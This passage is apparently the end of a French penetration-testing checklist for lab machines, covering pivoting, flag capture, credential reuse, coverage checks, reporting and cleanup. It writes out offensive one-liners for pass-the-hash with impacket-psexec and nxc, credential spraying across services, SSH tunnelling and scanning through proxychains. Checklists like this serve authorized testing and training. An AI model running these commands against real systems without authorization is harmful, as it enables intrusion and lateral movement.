- [ ] Ou VPN/SSH si tu as un accès shell SSH :: onglet Pivot « sshuttle » ou « SSH proxy SOCKS (-D) » {auto: sshuttle,ssh-socks}
- [ ] Nouvelle machine, sections 2 à 6 reprises à travers le tunnel :: proxychains nmap -sT -Pn --top-ports 1000 10.10.20.0/24 (ou directement via ligolo)

### Preuves

- [ ] Flags ou preuve minimale :: Linux cat /home/*/user.txt /root/root.txt ; Windows type C:\Users\*\Desktop\*.txt
- [ ] Capture d'écran de chaque étape clé :: commande, résultat, et preuve de la machine avec whoami && hostname && ip a (Windows : whoami & hostname & ipconfig)

## 8. Clôture : la machine est-elle vraiment terminée ?

### Réutilisation de tout ce qui a été trouvé

- [ ] Chaque utilisateur et mot de passe trouvés testés sur tous les services :: nxc smb $IP -u users.txt -p passwords.txt --no-bruteforce --continue-on-success (remplacer smb par ssh, rdp, winrm, ftp, mssql) et sur les panneaux web
- [ ] Chaque hash NTLM en Pass-the-Hash avant de le craquer :: nxc smb $IP -u administrator -H NTLM ; impacket-psexec $DOMAIN/user@$IP -hashes :NTLM
- [ ] Chaque clé privée sur chaque utilisateur et hôte :: ssh -i id_rsa -o IdentitiesOnly=yes user@$IP (utilisateurs de /etc/passwd)
- [ ] Chaque nouveau nom d'hôte ou domaine :: echo "$IP nouveau.htb" | sudo tee -a /etc/hosts puis relancer httpx et le fuzzing de vhosts
- [ ] Chaque port local découvert après accès :: ss -tulnp sur la cible, puis ssh -L 8080:127.0.0.1:PORT user@$IP (ou chisel) et tester depuis ta machine

### Contrôle de couverture

- [ ] Tous les ports ouverts ont une ligne dans notes.md :: diff <(cut -d: -f2 ports.txt | sort -un) <(grep -oE '^[0-9]+' notes.md | sort -un) (si chaque ligne de notes.md commence par le port)
- [ ] Aucun port filtered ou inconnu laissé sans vérification :: grep -E 'filtered|unknown' nmap/detail.nmap
- [ ] Aucun service sans recherche de version :: grep open nmap/detail.nmap puis vérifier qu'il y a un searchsploit ou vulnx noté par ligne
- [ ] Chaque application web a eu la section 5 en entier :: une case "fait" par port web et par vhost dans notes.md
- [ ] Pistes abandonnées notées avec la raison :: une ligne PISTE : abandonnée car RAISON (fermé, corrigé, hors scope)
- [ ] Relecture finale :: grep -iE 'pass|user|cred|key|token' notes.md pour vérifier que rien n'est resté sans test

### Rapport et nettoyage

- [ ] Findings rédigés :: pour chacun, titre, CVSS, description, étapes de reproduction (commandes exactes), preuve, impact, correctif
- [ ] Chaîne d'attaque résumée :: une ligne du type entrée, pivot(s), privilège maximal
- [ ] Tout ce qui a été déposé supprimé :: find / -mmin -600 -type f 2>/dev/null | grep -vE '^/(proc|sys|run|dev)' ; crontab -l ; cat ~/.ssh/authorized_keys ; Windows schtasks /query | findstr NOM ; net user
- [ ] Tunnels et listeners fermés :: ss -tulnp (attaquant et cible) ; pkill chisel ; pkill -f ligolo ; tmux kill-session -t NOM
- [ ] Données sensibles de loot/chiffrées ou supprimées selon la règle de l'engagement :: tar czf - loot | gpg -c > loot.tar.gz.gpg && rm -rf loot
- [ ] Rapport envoyé ou archivé
